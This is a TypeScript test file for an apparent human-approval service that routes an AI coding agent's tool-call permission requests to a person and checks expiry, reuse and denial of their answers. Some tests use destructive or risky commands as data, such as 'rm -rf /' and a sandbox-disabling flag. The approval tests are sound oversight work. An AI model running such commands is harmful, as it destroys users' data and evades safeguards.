				message: "Waiting for permission in Loopback. Make the same call again to keep waiting.",
			}),
		);
		const askId = (await asksIn(caller))[0] ?? "";
		const again = askPermission(caller, bash("pnpm test"));
		await reply(caller, askId, {
			outcome: "answered",
			version: 1,
			answers: [{ question: "1", selected: ["Allow"] }],
		});
		expect(answerOf(await again)).toBe(decided({ behavior: "allow" }));
		expect(await asksIn(caller)).toEqual([askId]);
	});

	it("keeps its question to the tool call: update_ask can't change it", async () => {
		const caller = callerIn(crypto.randomUUID());
		await askPermission(caller, bash("rm -rf /"), waiting(300));
		const askId = (await asksIn(caller))[0] ?? "";
		expect(
			await core().updateAsk(caller, {
				askId,
				questions: [{ question: 'Run "ls"?', options: [{ label: "Allow" }, { label: "Deny" }] }],
			}),
		).toEqual({
			outcome: "refused",
			status: 422,
			code: "content.invalid",
			message: `"questions" isn't for a permission prompt: its question is the tool call's own.`,
		});
	});

	it("for a caller that may only continue, opens nothing", async () => {
		const caller = callerIn(crypto.randomUUID());
		expect(
			await core().askPermission(caller, bash("pnpm test"), undefined, waiting(), "continue"),
		).toEqual({ outcome: "not_opened" });
		expect(await asksIn(caller)).toEqual([]);
	});
});

/** The caller's own store, which holds their agents' asks. */
const stubOf = (caller: Caller) => personStub(caller.space, caller.actor.id);

/** A PreToolUse hook's decision, as Claude Code reads it, key for key. */
const preDecided = (decision: JsonObject) =>
	JSON.stringify({ hookSpecificOutput: { hookEventName: "PreToolUse", ...decision } });

/** The same call, from a hook on PreToolUse: before Claude Code's own check. */
const fromPreToolUse = (input: PermissionInput): PermissionInput => ({
	...input,
	event: "PreToolUse",
});

const ALLOW_REPLY: Reply = {
	outcome: "answered",
	version: 1,
	answers: [{ question: "1", selected: ["Allow"] }],
};

/**
 * What a call on PreToolUse is told at once while the person hasn't decided: the hand-off, naming
 * the ask to wait on with read_ask before the call is made again.
 */
const handedOff = (askId: string) =>
	preDecided({
		permissionDecision: "deny",
		permissionDecisionReason: `This command reaches outside the machine, so Loopback put it to the person (ask ${askId}). Wait for their answer with Loopback's read_ask tool, askId "${askId}": it answers when they decide. Then make the same call again.`,
	});

/** The agent's turn ended, as Stop sends it; or a subagent's, as SubagentStop does. */
const turnEnds = (caller: Caller, agent?: string) =>
	answered(
		caller,
		agent === undefined
			? { event: "turn", session: "session-1" }
			: { event: "subagent_turn", session: "session-1", agent },
	);

/** `read_ask` on `askId`, through the binding, with `wait` when given one, as the edge passes it. */
const readingAsk = (caller: Caller, askId: string, wait?: Wait) =>
	core().readAsk(caller, { askId }, wait);

/** Waits until an agent is waiting on the ask, as a call still in flight comes to. */
const theWaitOn = async (caller: Caller, askId: string) => {
	for (let tries = 0; tries < 50; tries++) {
		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		if ((await read(caller, askId)).waiting) {
			return;
		}

		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		await pause(100);
	}

	throw new Error(`No agent waited on ${askId}.`);
};

describe("ask_permission from PreToolUse: the hand-off", () => {
	/** A push, as PermissionRequest's hook passes it on, and as PreToolUse's does. */
	const PUSH = bash("git push origin main");
	const PUSH_FIRST = fromPreToolUse(PUSH);

	/** A Bash call's input with `command`, and more of its fields. */
	const bashWith = (command: string, more: JsonObject = {}): PermissionInput => ({
		...PUSH_FIRST,
		input: JSON.stringify({ command, description: "Push it", ...more }),
	});

	/**
	 * A call on PreToolUse, made with the plan's whole wait, as its hook makes it, which answers at
	 * once all the same: the ask it is about, and its answer.
	 */
	const before = async (caller: Caller, input: PermissionInput = PUSH_FIRST, harness?: string) => {
		const started = Date.now();

		const outcome = await askPermission(
			caller,
			input,
			harness === undefined ? waiting(10_000) : { ...waiting(10_000), harness },
		);

		expect(Date.now() - started).toBeLessThan(5000);

		if (outcome.outcome !== "replied" && outcome.outcome !== "waiting") {
			throw new Error(JSON.stringify(outcome));
		}

		return { askId: outcome.askId, answer: outcome.message };
	};

	const ALLOW_ANSWER = preDecided({ permissionDecision: "allow" });

	const DENIED_WITH = preDecided({
		permissionDecision: "deny",
		permissionDecisionReason: "Push to a branch instead.",
	});

	const DENY_REPLY: Reply = {
		outcome: "answered",
		version: 1,
		answers: [{ question: "1", selected: ["Deny"], text: "Push to a branch instead." }],
	};

	const TEN_MINUTES = 10 * 60_000;

	it("answers at once, before the person decides, naming the ask to wait on with read_ask, and the same call again is told the same", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);

		expect(first.answer).toBe(handedOff(first.askId));
		expect(await openIn(caller)).toEqual([first.askId]);

		const prompt = await read(caller, first.askId);
		expect(prompt.kind === "question" && prompt.permission?.event).toBe("PreToolUse");

		expect(await before(caller)).toEqual(first);
		expect(await asksIn(caller)).toEqual([first.askId]);
	});

	it("hands the person's Allow to the same call made again, once: the call after it asks afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);

		expect(await before(caller)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });

		const after = await before(caller);
		expect(after.askId).not.toBe(first.askId);
		expect(after.answer).toBe(handedOff(after.askId));
	});

	it("hands one Allow to one of two identical calls made at the same moment: the other is a new call, put to the person afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);

		const both = await Promise.all([before(caller), before(caller)]);
		const allowed = both.filter(({ answer }) => answer === ALLOW_ANSWER);
		const other = both.find(({ answer }) => answer !== ALLOW_ANSWER);

		expect(allowed).toEqual([{ askId: first.askId, answer: ALLOW_ANSWER }]);
		expect(other?.askId).not.toBe(first.askId);
		expect(other?.answer).toBe(handedOff(other?.askId ?? ""));
	});

	it("never hands it to another call: other words, another operator between them, the same words quoted, spaced or commented otherwise, or another field of the call, its description and timeout among them", async () => {
		const caller = callerIn(crypto.randomUUID());
		const asked = bashWith("git push origin main && echo pushed");
		const first = await before(caller, asked);
		await reply(caller, first.askId, ALLOW_REPLY);

		const others = [
			bashWith("git push origin other && echo pushed"),
			bashWith("git push --force origin main && echo pushed"),
			bashWith("git push origin main; echo pushed"),
			bashWith("git push origin main | echo pushed"),
			bashWith("git push origin main && echo pushed && rm -rf build"),
			bashWith("git push 'origin' main && echo pushed"),
			bashWith(String.raw`git push origin \main && echo pushed`),
			bashWith("git  push origin main && echo pushed"),
			bashWith("git push origin main&&echo pushed"),
			bashWith("git push origin main &&\necho pushed"),
			bashWith("git push origin main && echo pushed\n"),
			bashWith("git push origin main && echo pushed # ship it"),
			bashWith("git push origin main && echo pushed", { description: "Push main to origin" }),
			bashWith("git push origin main && echo pushed", { timeout: 120_000 }),
			bashWith("git push origin main && echo pushed", { run_in_background: true }),
			bashWith("git push origin main && echo pushed", { dangerouslyDisableSandbox: true }),
		];

		for (const other of others) {
			// oxlint-disable-next-line no-await-in-loop -- each call is made once the one before it has answered, as an agent makes them: made together, they would race for the one Allow
			const answer = await before(caller, other);
			expect(answer.askId, other.input).not.toBe(first.askId);
			expect(answer.answer, other.input).toBe(handedOff(answer.askId));
		}

		// None of them took it: the call asked about still does.
		expect(await before(caller, asked)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });
	});

	it("never hands it to another session, another agent, or the same command from another directory", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);

		const others = [
			fromPreToolUse(bash("git push origin main", "session-2")),
			{ ...PUSH_FIRST, agent: "a1" },
			{ ...PUSH_FIRST, cwd: "/Users/ada/projects/elsewhere" },
		];

		for (const other of others) {
			// oxlint-disable-next-line no-await-in-loop -- each call is made once the one before it has answered, as agents make them: made together, they would race for the one Allow
			const answer = await before(caller, other);
			expect(answer.askId).not.toBe(first.askId);
			expect(answer.answer).toBe(handedOff(answer.askId));
		}

		expect(await before(caller)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });
	});

	it("hands a prompt's Allow to its next try up to ten minutes after the reply, and asks afresh after", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		holdWorkspace(caller.space, start);
		const asked = { ...PUSH, promptId: crypto.randomUUID() };
		const first = await askPermission(caller, asked, waiting(300));
		const askId = first.outcome === "waiting" ? first.askId : "";
		await reply(caller, askId, ALLOW_REPLY);

		const message = JSON.stringify({
			hookSpecificOutput: { hookEventName: "PermissionRequest", decision: { behavior: "allow" } },
		});

		const allowed = { outcome: "replied", askId, message };
		holdWorkspace(caller.space, start + 1000);
		expect(await askPermission(caller, asked, waiting(300))).toMatchObject(allowed);
		holdWorkspace(caller.space, start + TEN_MINUTES);
		expect(await askPermission(caller, asked, waiting(300))).toMatchObject(allowed);

		holdWorkspace(caller.space, start + TEN_MINUTES + 1000);
		const later = await askPermission(caller, asked, waiting(300));
		expect(later.outcome).toBe("waiting");
		expect(later.outcome === "waiting" && later.askId).not.toBe(askId);
	});

	it("makes an ask put from PreToolUse the prompt's own: its Allow is the prompt's next try's, past the hand-back's two seconds", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		holdWorkspace(caller.space, start);
		const first = await before(caller);
		const asked = { ...PUSH, event: "PermissionRequest" as const, promptId: crypto.randomUUID() };
		const joined = await askPermission(caller, asked, waiting(300));
		expect(joined).toMatchObject({ outcome: "waiting", askId: first.askId });
		await reply(caller, first.askId, ALLOW_REPLY);
		const handed = await askPermission(caller, asked, waiting(300));
		expect(handed).toMatchObject({ outcome: "replied", askId: first.askId });
		holdWorkspace(caller.space, start + 5000);

		expect(await askPermission(caller, asked, waiting(300))).toEqual(handed);
	});

	it("forgets whose prompt a reply was handed to once it is too old to hand again, at any turn's end", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		holdWorkspace(caller.space, start);
		const asked = { ...PUSH, promptId: crypto.randomUUID() };
		const first = await askPermission(caller, asked, waiting(300));
		const askId = first.outcome === "waiting" ? first.askId : "";
		await reply(caller, askId, ALLOW_REPLY);
		await askPermission(caller, asked, waiting(300));
		expect(await promptsOn(caller, askId)).toEqual([asked.promptId]);

		const another = { event: "turn", session: "another-session" } as const;
		await core().terminalAnswered(caller, another);
		expect(await promptsOn(caller, askId)).toEqual([asked.promptId]);
		holdWorkspace(caller.space, start + TEN_MINUTES + 1000);
		await core().terminalAnswered(caller, another);
		expect(await promptsOn(caller, askId)).toEqual([null]);
	});

	it("takes an Allow up to ten minutes old", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		holdWorkspace(caller.space, start);
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);
		holdWorkspace(caller.space, start + TEN_MINUTES);

		expect(await before(caller)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });
	});

	it("voids an Allow more than ten minutes old, which no call takes, and puts the call to the person afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		holdWorkspace(caller.space, start);
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);
		holdWorkspace(caller.space, start + TEN_MINUTES + 1000);

		const later = await before(caller);
		expect(later.askId).not.toBe(first.askId);
		expect(later.answer).toBe(handedOff(later.askId));
		expect(await repliesOn(caller, first.askId)).toEqual([{ delivered: 0, voided: 1 }]);

		// Nor does a PermissionRequest for the call, which would have been handed it back.
		const prompted = await askPermission(caller, PUSH, waiting(300));
		expect(prompted.outcome === "waiting" && prompted.askId).toBe(later.askId);
	});

	it("answers Deny with the person's words, and the same to every call made again for ten minutes, opening nothing", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		holdWorkspace(caller.space, start);
		const first = await before(caller);
		await reply(caller, first.askId, DENY_REPLY);

		expect(await before(caller)).toEqual({ askId: first.askId, answer: DENIED_WITH });
		holdWorkspace(caller.space, start + TEN_MINUTES);
		expect(await before(caller)).toEqual({ askId: first.askId, answer: DENIED_WITH });
		expect(await asksIn(caller)).toEqual([first.askId]);

		holdWorkspace(caller.space, start + TEN_MINUTES + 1000);
		const later = await before(caller);
		expect(later.askId).not.toBe(first.askId);
		expect(later.answer).toBe(handedOff(later.askId));
	});

	it("says it was denied when the person gave no words, and never allows on words alone", async () => {
		const caller = callerIn(crypto.randomUUID());
		const bare = await before(caller);
		await reply(caller, bare.askId, {
			outcome: "answered",
			version: 1,
			answers: [{ question: "1", selected: ["Deny"] }],
		});
		expect((await before(caller)).answer).toBe(
			preDecided({ permissionDecision: "deny", permissionDecisionReason: "Denied in Loopback." }),
		);

		const elsewhere = callerIn(crypto.randomUUID());
		const worded = await before(elsewhere);
		await reply(elsewhere, worded.askId, {
			outcome: "answered",
			version: 1,
			answers: [{ question: "1", selected: [], text: "allow" }],
		});
		expect((await before(elsewhere)).answer).toBe(
			preDecided({ permissionDecision: "deny", permissionDecisionReason: "allow" }),
		);
	});

	it("answers a dismissal with ask, so the harness's own prompt decides, once, naming the harness as the edge names it", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, { outcome: "dismissed" });

		expect(await before(caller, PUSH_FIRST, "Claude Code")).toEqual({
			askId: first.askId,
			answer: preDecided({
				permissionDecision: "ask",
				permissionDecisionReason: "Loopback gave no decision, so Claude Code asks here.",
			}),
		});

		const after = await before(caller);
		expect(after.askId).not.toBe(first.askId);
	});

	it("names the agent in its ask where the edge names no harness, as an older edge's call names none", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, { outcome: "dismissed" });

		expect((await before(caller)).answer).toBe(
			preDecided({
				permissionDecision: "ask",
				permissionDecisionReason: "Loopback gave no decision, so the agent asks here.",
			}),
		);
	});

	it("answers asked back as deny, with the question and the update_ask move", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, { outcome: "follow_up", question: "Which remote?" });

		expect((await before(caller)).answer).toBe(
			preDecided({
				permissionDecision: "deny",
				permissionDecisionReason: `They asked back on question "Run "git push origin main"?" (${first.askId}): Which remote?\nNext: update_ask (askId "${first.askId}") with your answer in message, then make the same call again for their decision.`,
			}),
		);
	});

	it("closes a prompt the agent never made the call again on when its turn ends, as Stop and SubagentStop send it, so it never stays in the inbox", async () => {
		const caller = callerIn(crypto.randomUUID());
		const main = await before(caller);
		const sub = await before(caller, { ...PUSH_FIRST, agent: "a1" });

		expect(await turnEnds(caller)).toEqual(closed(1));
		expect(await standing(caller, main.askId)).toEqual(closedAs(TURN_ENDED));
		expect(await openIn(caller)).toEqual([sub.askId]);

		expect(await turnEnds(caller, "a1")).toEqual(closed(1));
		expect(await standing(caller, sub.askId)).toEqual(closedAs(TURN_ENDED));
		expect(await openIn(caller)).toEqual([]);
	});

	it("voids at the turn's end an Allow given late that the call never took, and a Deny: the same call after asks afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const allowed = await before(caller);
		await reply(caller, allowed.askId, ALLOW_REPLY);
		const denied = await before(caller, bashWith("pnpm publish"));
		await reply(caller, denied.askId, DENY_REPLY);
		expect((await before(caller, bashWith("pnpm publish"))).answer).toBe(DENIED_WITH);

		await turnEnds(caller);

		for (const input of [PUSH_FIRST, bashWith("pnpm publish")]) {
			// oxlint-disable-next-line no-await-in-loop -- each call is made once the one before it has answered, as an agent makes them
			const after = await before(caller, input);
			expect([allowed.askId, denied.askId]).not.toContain(after.askId);
			expect(after.answer).toBe(handedOff(after.askId));
		}
	});

	it("hands the Allow back to one of two PermissionRequest calls made at once for the call, never both: the other is put to the person afresh", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);
		expect(await before(caller)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });

		const both = await Promise.all([
			askPermission(caller, PUSH, waiting(300)),
			askPermission(caller, PUSH, waiting(300)),
		]);

		const allowed = both.filter((call) => answerOf(call) === decided({ behavior: "allow" }));
		expect(allowed).toHaveLength(1);
		expect(allowed[0]?.outcome === "replied" && allowed[0].askId).toBe(first.askId);
		const other = both.find((call) => !allowed.includes(call));
		expect(other).toMatchObject({ outcome: "waiting" });
		expect(other?.outcome === "waiting" && other.askId).not.toBe(first.askId);
	});

	it("hands the Allow its call took on to the PermissionRequest an ask rule shows next for it, once, so the person is asked once", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);
		expect(await before(caller)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });

		// An `ask` rule of the person's settings prompts after PreToolUse's allow: the same Allow. A
		// call that is not that one to the letter is not handed it, and asks afresh.
		const reworded = { ...PUSH, input: JSON.stringify({ command: "git push 'origin' main" }) };
		const other = await askPermission(caller, reworded, waiting(300));
		expect(other.outcome === "waiting" && other.askId).not.toBe(first.askId);

		const prompted = await askPermission(caller, PUSH, waiting(300));
		expect(prompted.outcome === "replied" && prompted.askId).toBe(first.askId);
		expect(answerOf(prompted)).toBe(decided({ behavior: "allow" }));

		// Once: the same call again, from either event, is a new call, and asks afresh.
		const later = await askPermission(caller, PUSH, waiting(300));
		expect(later).toMatchObject({ outcome: "waiting" });
		expect(later.outcome === "waiting" && later.askId).not.toBe(first.askId);
	});

	/**
	 * How long after a call on PreToolUse took the Allow the PermissionRequest for it is handed it
	 * back: written out, not imported, so the window set back to what it was fails here.
	 */
	const HAND_BACK_MS = 2000;

	/**
	 * The Allow a call on PreToolUse took, and the PermissionRequest for the same call made `ms`
	 * after it, on the stores' clock, which the window is read against.
	 */
	const promptedAfter = async (ms: number) => {
		const caller = callerIn(crypto.randomUUID());
		holdWorkspace(caller.space, Date.now());
		const first = await before(caller);
		await reply(caller, first.askId, ALLOW_REPLY);
		expect(await before(caller)).toEqual({ askId: first.askId, answer: ALLOW_ANSWER });

		const [taken] = await deliveries(caller, first.askId);
		const deliveredAt = taken?.["deliveredAt"];

		if (!Predicate.isString(deliveredAt)) {
			throw new Error(`The Allow on ${first.askId} was never taken.`);
		}

		holdWorkspace(caller.space, Date.parse(deliveredAt) + ms);

		return { askId: first.askId, prompted: await askPermission(caller, PUSH, waiting(300)) };
	};

	it.each([HAND_BACK_MS - 1, HAND_BACK_MS])(
		"hands the Allow back to the PermissionRequest made %i ms after the call that took it",
		async (ms) => {
			const { askId, prompted } = await promptedAfter(ms);

			expect(prompted.outcome === "replied" && prompted.askId).toBe(askId);
			expect(answerOf(prompted)).toBe(decided({ behavior: "allow" }));
		},
	);

	it("puts a PermissionRequest made more than two seconds after the call that took the Allow to the person afresh", async () => {
		const { askId, prompted } = await promptedAfter(HAND_BACK_MS + 1);

		expect(prompted).toMatchObject({ outcome: "waiting" });
		expect(prompted.outcome === "waiting" && prompted.askId).not.toBe(askId);
	});

	it("is one prompt with the PermissionRequest that rejoins it before the person decides, which waits for their decision and shows it asked in the terminal too", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await before(caller);

		const again = askPermission(caller, PUSH);
		await theWaitOn(caller, first.askId);
		await reply(caller, first.askId, ALLOW_REPLY);
		const answeredAgain = await again;

		expect(answeredAgain.outcome === "replied" && answeredAgain.askId).toBe(first.askId);
		expect(answerOf(answeredAgain)).toBe(decided({ behavior: "allow" }));
		expect(await asksIn(caller)).toEqual([first.askId]);

		const ask = await read(caller, first.askId);
		expect(ask.kind === "question" && ask.permission?.event).toBe("PermissionRequest");
	});
});

describe("read_ask on a permission prompt a hook put to the person", () => {
	const PUSH_FIRST = fromPreToolUse(bash("git push origin main"));

	/** The prompt PreToolUse's call put to the person, which answered at once. */
	const handedOver = async (caller: Caller) => {
		const outcome = await askPermission(caller, PUSH_FIRST, waiting(10_000));

		if (outcome.outcome !== "waiting") {
			throw new Error(JSON.stringify(outcome));
		}

		return outcome.askId;
	};

	it("waits for the person's decision, and never takes it: the same call made again does", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await handedOver(caller);
		const started = Date.now();
		let settled = false;

		const reading = readingAsk(caller, askId, waiting(10_000)).finally(() => {
			settled = true;
		});

		await theWaitOn(caller, askId);
		expect(settled).toBe(false);
		await reply(caller, askId, ALLOW_REPLY);
		const shown = await reading;

		expect(Date.now() - started).toBeLessThan(5000);
		expect(shown.outcome === "read" && shown.ask.status).toBe("closed");
		expect(shown.outcome === "read" && shown.message).toContain("Allow");
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 0, voided: 0 }]);

		const again = await askPermission(caller, PUSH_FIRST, waiting(10_000));
		expect(again.outcome === "replied" && again.askId).toBe(askId);
		expect(answerOf(again)).toBe(preDecided({ permissionDecision: "allow" }));
	});

	it("tells the agent, once the person dismisses the prompt, to make the same call again and answer it in the terminal, read or followed as a task", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await handedOver(caller);
		expect(await readingAsk(caller, askId)).toMatchObject({ outcome: "started" });
		const reading = readingAsk(caller, askId, waiting(10_000));
		await theWaitOn(caller, askId);
		await reply(caller, askId, { outcome: "dismissed" });
		const shown = await reading;

		expect(shown.outcome === "read" && shown.message.split("\n\n").at(-1)).toBe(
			"They dismissed it to answer it in the terminal instead. Next: make the same call again, and the agent's own prompt asks them there.",
		);

		const done = await core().followTask(caller, `${askId}:0`);
		expect(done?.status === "completed" && done.message).toBe(
			`Dismissed: question "Use Bash?" (${askId}), to answer it in the terminal instead. Next: make the same call again, and the agent's own prompt asks them there.`,
		);
	});

	it("reads a dismissed question of the agent's own as ever, read or followed as a task", async () => {
		const caller = callerIn(crypto.randomUUID());

		const own = await core().askQuestion(
			caller,
			{ questions: [{ question: "Which port?" }], project: "loopback" },
			undefined,
			undefined,
			undefined,
		);

		if (own.outcome !== "started") {
			throw new Error(own.outcome);
		}

		await reply(caller, own.askId, { outcome: "dismissed" });
		const shown = await readingAsk(caller, own.askId, waiting(10_000));

		// Its days stand in for the day it ran on.
		expect(
			shown.outcome === "read" && shown.message.replaceAll(/\b\d{1,2} [A-Z][a-z]{2}\b/g, "<day>"),
		).toBe(
			[
				`question "Which port?" (${own.askId}) · loopback · version 1`,
				"Opened <day>; closed <day>: dismissed.",
				"",
				"Question 1: Which port?",
				"",
				"Thread:",
				"<day> · They dismissed it.",
			].join("\n"),
		);

		const done = await core().followTask(caller, `${own.askId}:0`);
		expect(done?.status === "completed" && done.message).toBe(
			`Dismissed: question "Which port?" (${own.askId}). Carry on with your best judgement, or ask differently.`,
		);
	});

	it("wakes when the agent's turn ends and closes the prompt", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await handedOver(caller);
		const reading = readingAsk(caller, askId, waiting(10_000));
		await theWaitOn(caller, askId);
		await answered(caller, { event: "turn", session: "session-1" });
		const shown = await reading;

		expect(shown.outcome === "read" && shown.ask.status).toBe("closed");
	});

	it("answers with the prompt as it stands when the wait runs out", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await handedOver(caller);
		const shown = await readingAsk(caller, askId, waiting(500));

		expect(shown.outcome === "read" && shown.ask.status).toBe("awaiting_human");
	});

	it("answers at once on a prompt already decided, and on an agent's own question", async () => {
		const caller = callerIn(crypto.randomUUID());
		const decidedId = await handedOver(caller);
		await reply(caller, decidedId, ALLOW_REPLY);

		const own = await core().askQuestion(
			caller,
			{ questions: [{ question: "Which port?" }], project: "loopback" },
			undefined,
			undefined,
			undefined,
		);

		if (own.outcome !== "started") {
			throw new Error(own.outcome);
		}

		for (const askId of [decidedId, own.askId]) {
			const started = Date.now();
			// oxlint-disable-next-line no-await-in-loop -- each read is timed alone
			const shown = await readingAsk(caller, askId, waiting(10_000));
			expect(Date.now() - started, askId).toBeLessThan(2000);
			expect(shown.outcome, askId).toBe("read");
			// oxlint-disable-next-line no-await-in-loop -- and read alone without a wait
			expect((await readingAsk(caller, askId)).outcome, askId).toBe("read");
		}
	});

	it("given no wait, starts a task that follows the prompt to the person's decision, and takes nothing either", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = await handedOver(caller);
		const shown = await readingAsk(caller, askId);

		expect(shown).toMatchObject({ outcome: "started", taskId: `${askId}:0`, askId, turn: 0 });
		expect(await core().followTask(caller, `${askId}:0`)).toMatchObject({ status: "working" });

		await reply(caller, askId, ALLOW_REPLY);
		const done = await core().followTask(caller, `${askId}:0`);
		expect(done).toMatchObject({ status: "completed", askId });
		expect(done?.status === "completed" && done.message).toContain("Allow");
		expect(await repliesOn(caller, askId)).toEqual([{ delivered: 0, voided: 0 }]);

		const again = await askPermission(caller, PUSH_FIRST, waiting(10_000));
		expect(again.outcome === "replied" && again.askId).toBe(askId);
		expect(answerOf(again)).toBe(preDecided({ permissionDecision: "allow" }));
	});
});

/** The permission prompt a call with `input` opens, as the inbox reads it. */
const promptedAsk = async (caller: Caller, input: PermissionInput) => {
	const call = askPermission(caller, input, waiting(300));
	const ask = await read(caller, await openedIn(caller));
	await call;

	return ask;
};

/** Runs SQL against the caller's own store. */
const exec = (caller: Caller, query: string) =>
	runInDurableObject(stubOf(caller), (_, state) => state.storage.sql.exec(query).toArray());

describe("a permission prompt's tool call", () => {
	const DEPLOY =
		'{"command":"wrangler deploy --env production","description":"Deploy billing-api","timeout":600000}';

	it("carries the tool call on a permission prompt, whole, for the inbox to draw", async () => {
		const caller = callerIn(crypto.randomUUID());

		const ask = await promptedAsk(caller, {
			tool: "Bash",
			input: DEPLOY,
			session: "s",
			cwd: "/w/billing-api",
		});

		expect(ask.kind === "question" && ask.permission).toEqual({
			tool: "Bash",
			input: DEPLOY,
			cwd: "/w/billing-api",
		});
	});

	it("says the event its hook runs on when the call names it, and none when it doesn't", async () => {
		const call = { tool: "Bash", input: DEPLOY, session: "s", cwd: "/w/billing-api" };

		const named = await promptedAsk(callerIn(crypto.randomUUID()), {
			...call,
			event: "PermissionRequest",
		});

		const unnamed = await promptedAsk(callerIn(crypto.randomUUID()), call);

		expect(named.kind === "question" && named.permission?.event).toBe("PermissionRequest");
		expect(unnamed.kind === "question" && Object.keys(unnamed.permission ?? {})).toEqual([
			"tool",
			"input",
			"cwd",
		]);
	});

	it.each([
		["input that isn't a JSON object", "Bash", "rm -rf build && echo {"],
		[
			"a Write's whole content",
			"Write",
			JSON.stringify({ file_path: "/w/a.txt", content: "x".repeat(20_000) }),
		],
		["a tool it doesn't know, with nothing", "mcp__loopback__note", "{}"],
	])("carries %s as the hook passed it", async (_, tool, input) => {
		const caller = callerIn(crypto.randomUUID());
		const ask = await promptedAsk(caller, { tool, input, session: "s", cwd: "/w/notes" });
		expect(ask.kind === "question" && ask.permission).toEqual({ tool, input, cwd: "/w/notes" });
	});

	it("carries it in the inbox's first frame, and to the same call again, which rejoins the prompt", async () => {
		const caller = callerIn(crypto.randomUUID());
		const input = bash("pnpm deploy");
		const ask = await promptedAsk(caller, input);

		const carried = { tool: "Bash", input: input.input, cwd: input.cwd };

		const { body } = ok(await core().Snapshots_read(caller, {}));
		expect(body.open.map((openAsk) => openAsk.kind === "question" && openAsk.permission)).toEqual([
			carried,
		]);
		const again = await askPermission(caller, input, waiting(300));
		expect(again).toMatchObject({ outcome: "waiting", askId: ask.id });
		expect(await asksIn(caller)).toEqual([ask.id]);
	});

	it("opens without it when the question and it together would pass an ask's size, its context whole", async () => {
		const caller = callerIn(crypto.randomUUID());
		// Well within an ask as a question alone, and past one with the tool call beside it.
		const content = "x".repeat(150 * 1024);
		const input = JSON.stringify({ file_path: "/w/big.txt", content });
		const ask = await promptedAsk(caller, { tool: "Write", input, session: "s", cwd: "/w" });
		expect(ask).not.toHaveProperty("permission");

		if (ask.kind !== "question") {
			throw new Error(ask.kind);
		}

		expect(ask.prompt.questions[0]?.question).toBe("Write big.txt?");
		expect(ask.prompt.context).toContain(`\`\`\`\n${content}\n\`\`\``);
	});

	it("is refused as before when the question alone passes an ask's size, opening nothing", async () => {
		const caller = callerIn(crypto.randomUUID());
		const input = JSON.stringify({ file_path: "/w/big.txt", content: "x".repeat(MAX_ASK_BYTES) });
		expect(
			await askPermission(caller, { tool: "Write", input, session: "s", cwd: "/w" }, waiting(300)),
		).toMatchObject({ outcome: "refused", status: 422, code: "content.invalid" });
		expect(await asksIn(caller)).toEqual([]);
	});

	it("carries no tool call on an agent's own question", async () => {
		const caller = callerIn(crypto.randomUUID());

		const asked = await core().askQuestion(
			caller,
			{ questions: [{ question: "Deploy billing-api?" }], project: "billing-api" },
			undefined,
			undefined,
			undefined,
		);

		if (asked.outcome !== "started") {
			throw new Error(JSON.stringify(asked));
		}

		expect(await read(caller, asked.askId)).not.toHaveProperty("permission");
	});

	it("runs the new migration twice without harm, keeping the tool call it carries", async () => {
		const caller = callerIn(crypto.randomUUID());
		const ask = await promptedAsk(caller, bash("pnpm test"));
		// As when the migrations from it on are run anew: forgotten, and the store started again.
		await exec(
			caller,
			"DELETE FROM effect_sql_migrations WHERE migration_id >= (SELECT migration_id FROM effect_sql_migrations WHERE name = 'hook_request')",
		);
		await evictDurableObject(stubOf(caller));
		expect(
			await exec(caller, "SELECT name FROM effect_sql_migrations WHERE name = 'hook_request'"),
		).toEqual([{ name: "hook_request" }]);
		expect(
			await exec(caller, "SELECT name FROM pragma_table_info('asks') WHERE name = 'hook_request'"),
		).toEqual([{ name: "hook_request" }]);
		const kept = await read(caller, ask.id);
		expect(kept.kind === "question" && kept.permission).toEqual(
			ask.kind === "question" && ask.permission,
		);
		expect(ask.kind === "question" && ask.permission).toMatchObject({ tool: "Bash" });
	});
});

/** Says no one has waited on the ask since `minutes` ago. */
const waitedLast = (caller: Caller, askId: string, minutes: number) =>
	runInDurableObject(stubOf(caller), (_, state) => {
		state.storage.sql.exec(
			"UPDATE asks SET last_waited_at = ? WHERE id = ?",
			new Date(Date.now() - minutes * 60_000).toISOString(),
			askId,
		);
	});

describe("a hook's ask", () => {
